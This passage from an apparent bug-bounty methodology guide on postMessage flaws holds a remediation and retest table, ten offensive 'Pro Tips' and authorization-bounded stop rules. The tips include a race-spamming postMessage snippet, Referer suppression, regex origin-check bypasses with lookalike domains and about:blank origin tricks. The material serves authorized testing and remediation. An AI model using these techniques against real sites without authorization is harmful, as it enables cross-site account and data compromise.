| Step-up auth, rate limits and audit logging on maintenance features | A password or MFA re-prompt, or a fresh short-lived token, for each privileged action; a rate limit; an immutable audit entry naming actor, node and command | Replay the session and attempt one harmless command: a re-prompt or a step-up token request proves the control; then check that the audit log records the attempt, and repeat twice to see a rate limit |
| Retire dead pages | Archived URLs answer 404 or 410, redirect to the current app or login, old bundles removed, no permissive CORS | Request every archived candidate from the CDX list after the fix; each must be dead. The list that found the page is the retest list |

Row 3 breaks this chain at the root. Rows 1 and 4 stop delivery, row 2 stops handler abuse, row 5 caps the blast radius, row 6 removes the surface. Report the missing row, not just the symptom.

## Pro Tips

1. **Audit third-party scripts first.** Marketo `forms2.js`, Drift widget, HubSpot, Intercom -- these propagate the same vulnerable postMessage handler across every customer site. One handler bug = hundreds of targets.

2. **`window.frames[0]` bypasses name randomization.** When a frame name is randomized (e.g., `mktoFormsXDIframe + Math.random()`), positional indexing still works. Use `targetWindow.frames[0]`, `targetWindow.frames[1]`, etc.

3. **Treat the allowed origin as your next XSS target.** When a handler validates `event.origin === "https://widgets.example.com"`, pivot: find XSS on `widgets.example.com` (even on a preview/test page). XSS there defeats the origin check on every site using that widget.

4. **Spam wins races.** Use `setInterval(() => target.postMessage(payload, "*"), 250)` to outpace legitimate messages. Interleave benign and malicious payloads to defeat single-validation gates that check the first message and trust subsequent ones.

5. **OAuth `state` is an input, not a nonce.** When `state` is structured (JSON, base64), decompose every field. If any field influences a security decision (targetOrigin, redirect, role), it is a separate attack vector. The $1M Google bounty came from a JSON `state.origin` field controlling targetOrigin.

6. **`String.search()` silently converts strings to RegExp.** Every `.` in the attacker's origin becomes a wildcard. Register a domain where dots in the trusted host align with any character: `d.gits.co` matches `digits.com` inside `search()`.

7. **Empty Referer fails open.** When a bridge uses Referer as its trust anchor, suppress it with `<meta name="referrer" content="no-referrer">`. The bridge sees empty Referer and often skips validation entirely. Test with: `Referrer-Policy: no-referrer`, `rel="noreferrer"`, `data:` URI parent, sandbox iframe.

8. **`about:blank` inherits the parent's origin.** Navigate a nested iframe to `about:blank`; it inherits the embedding page's origin. If the target sends `postMessage("*")` to what it thinks is its own child frame, your `about:blank` frame receives it.

9. **Check ALL sibling handlers after a fix.** When a postMessage handler is patched for one message type (e.g., `Shopify.API.Modal.open`), test every other message type in the same dispatch (`Shopify.API.Modal.initialize`, `Shopify.API.pushState`). Patches target specific strings, not the general validation.

10. **Library APIs are primitives when you control the caller.** Google Analytics `ga()` has cookie read/write paths. Stripe.js has DOM mutation paths. When postMessage lets you call any library function with attacker-controlled args, map the library's full API for dangerous capabilities.

## Stop Rules

Stop as soon as one token, one successful replay and one non-destructive command prove the chain; the proof is the sequence, not the depth. Do not pivot into customer data, databases, backups or other tenants, do not read secrets, and do not install persistence, create accounts, schedule jobs, drop a web shell or start a reverse shell. Report immediately if the target is production-critical (physical access control, medical, financial, industrial control): stop at the first proven step and report, because the next command could affect people. If a sensitive record or secret appears in any output, stop, do not use or copy it, and disclose only that the access exists. When you are unsure whether the next step is still inside the program's authorization, stop and ask the program.
